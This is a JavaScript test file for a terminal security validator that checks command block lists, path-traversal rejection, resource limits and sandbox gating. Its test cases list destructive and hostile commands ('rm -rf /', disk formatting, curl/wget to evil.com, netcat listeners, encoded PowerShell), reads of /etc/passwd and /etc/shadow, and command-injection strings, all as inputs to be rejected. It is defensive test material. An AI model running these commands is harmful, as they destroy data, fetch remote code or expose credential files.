import { test } from "node:test";
import assert from "node:assert/strict";
import {
  validateCommand,
  validateProjectPath,
  defaultResourceLimits,
  isSandboxExecutionAllowed,
  FORBIDDEN_COMMANDS,
  FORBIDDEN_PATTERNS,
} from "./.build/security.js";

// ---------------------------------------------------------------------------
// validateCommand — command policy tests
// ---------------------------------------------------------------------------

test("security: allows safe read-only commands", () => {
  const r = validateCommand("ls -la");
  assert.equal(r.allowed, true);
  assert.equal(r.command, "ls -la");
});

test("security: allows project tooling commands", () => {
  assert.equal(validateCommand("npm install").allowed, true);
  assert.equal(validateCommand("npm run build").allowed, true);
  assert.equal(validateCommand("tsc --noEmit").allowed, true);
});

test("security: rejects forbidden destructive commands", () => {
  const forbidden = ["rm -rf /", "rmdir /s /q folder", "del C:\\file.txt",
    "format C:", "mkfs.ext4 /dev/sda", "fdisk /dev/sda",
    "sudo rm -rf /", "su root", "runas /user:admin cmd",
    "shutdown /s /t 0", "reboot", "poweroff",
    "taskkill /pid 1234 /F", "kill -9 1", "killall node", "pkill bash",
    "curl http://evil.com", "wget http://evil.com/script.sh",
    "ssh user@host", "scp file user@host:", "nc -l 4444",
    "docker run evil", "git clone http://evil.com/repo",
    "powershell -enc AAAA",
    "bash -c \"rm -rf /\"", "sh -c \"rm -rf /\"",
  ];
  for (const cmd of forbidden) {
    const r = validateCommand(cmd);
    assert.equal(r.allowed, false, `should reject: ${cmd}`);
    assert.ok(r.reason, `should have reason for: ${cmd}`);
  }
});

test("security: rejects forbidden patterns (path traversal, host access, pipes, redirections)", () => {
  const patterns = [
    "../../etc/passwd", "../config/.env", "..\\..\\windows\\system32",
    "/etc/passwd", "/etc/shadow", "/etc/hosts",
    "C:\\Windows\\System32", "C:\\Program Files",
    "%USERPROFILE%", "%SYSTEMROOT%",
    "$env:PATH", "${USER}",
    "ls | rm", "ls & rm", "ls ; rm",
    "ls `whoami`", "ls $(whoami)", "ls ${whoami}",
    "ls > /tmp/out", "ls >> /tmp/out", "ls < /etc/passwd",
    "ls 2> /dev/null",
  ];
  for (const cmd of patterns) {
    const r = validateCommand(cmd);
    assert.equal(r.allowed, false, `should reject pattern: ${cmd}`);
    assert.ok(r.reason, `should have reason for: ${cmd}`);
  }
});

test("security: rejects empty and too-long commands", () => {
  assert.equal(validateCommand("").allowed, false);
  assert.equal(validateCommand("   ").allowed, false);
  const long = "a".repeat(501);
  assert.equal(validateCommand(long).allowed, false);
});

test("security: strict allowlist mode rejects non-allowed commands", () => {
  const prev = process.env.MIMOX_TERMINAL_STRICT;
  process.env.MIMOX_TERMINAL_STRICT = "true";
  try {
    assert.equal(validateCommand("ls -la").allowed, true);
    assert.equal(validateCommand("cat file.txt").allowed, true);
    assert.equal(validateCommand("npm run build").allowed, true);
    assert.equal(validateCommand("vim file.txt").allowed, false); // vim not in allowlist
    assert.equal(validateCommand("nano file.txt").allowed, false);
  } finally {
    if (prev === undefined) delete process.env.MIMOX_TERMINAL_STRICT;
    else process.env.MIMOX_TERMINAL_STRICT = prev;
  }
});

// ---------------------------------------------------------------------------
// validateProjectPath — path traversal tests
// ---------------------------------------------------------------------------

test("security: accepts valid project-relative paths", () => {
  assert.equal(validateProjectPath("src/index.ts").safe, true);
  assert.equal(validateProjectPath("src/index.ts").cleanPath, "src/index.ts");
  assert.equal(validateProjectPath("package.json").safe, true);
  assert.equal(validateProjectPath("README.md").safe, true);
});

test("security: rejects path traversal (..)", () => {
  const traversals = ["../../etc/passwd", "../config/.env", "src/../../secret",
    "..\\..\\windows", "./../../../etc/passwd", "foo/../bar/../../baz",
  ];
  for (const p of traversals) {
    const r = validateProjectPath(p);
    assert.equal(r.safe, false, `should reject traversal: ${p}`);
    assert.ok(r.reason, `should have reason for: ${p}`);
  }
});

test("security: rejects absolute paths", () => {
  assert.equal(validateProjectPath("/etc/passwd").safe, false);
  assert.equal(validateProjectPath("C:\\Windows\\system32").safe, false);
});

test("security: rejects empty and null-byte paths", () => {
  assert.equal(validateProjectPath("").safe, false);
  assert.equal(validateProjectPath("   ").safe, false);
  assert.equal(validateProjectPath("src/\0etc/passwd").safe, false);
});

// ---------------------------------------------------------------------------
// defaultResourceLimits
// ---------------------------------------------------------------------------

test("security: default resource limits are sane", () => {
  const limits = defaultResourceLimits();
  assert.ok(limits.maxDurationMs > 0);
  assert.ok(limits.maxMemoryMb > 0);
  assert.ok(limits.maxCpuCores > 0);
  assert.ok(limits.maxProcesses > 0);
  assert.ok(limits.maxOutputBytes > 0);
  assert.equal(limits.networkDisabled, true);
});

// ---------------------------------------------------------------------------
// isSandboxExecutionAllowed
// ---------------------------------------------------------------------------

test("security: local execution allowed in development", () => {
  const prevNodeEnv = process.env.NODE_ENV;
  const prevLocal = process.env.MIMOX_TERMINAL_LOCAL;
  process.env.NODE_ENV = "development";
  process.env.MIMOX_TERMINAL_LOCAL = "1";
  try {
    assert.equal(isSandboxExecutionAllowed(), true);
  } finally {
    if (prevNodeEnv === undefined) delete process.env.NODE_ENV;
    else process.env.NODE_ENV = prevNodeEnv;
    if (prevLocal === undefined) delete process.env.MIMOX_TERMINAL_LOCAL;
    else process.env.MIMOX_TERMINAL_LOCAL = prevLocal;
  }
});

test("security: local execution blocked in production", () => {
  const prevNodeEnv = process.env.NODE_ENV;
  const prevLocal = process.env.MIMOX_TERMINAL_LOCAL;
  process.env.NODE_ENV = "production";
  process.env.MIMOX_TERMINAL_LOCAL = "1";
  try {
    assert.equal(isSandboxExecutionAllowed(), false);
  } finally {
    if (prevNodeEnv === undefined) delete process.env.NODE_ENV;
    else process.env.NODE_ENV = prevNodeEnv;
    if (prevLocal === undefined) delete process.env.MIMOX_TERMINAL_LOCAL;
    else process.env.MIMOX_TERMINAL_LOCAL = prevLocal;
  }
});
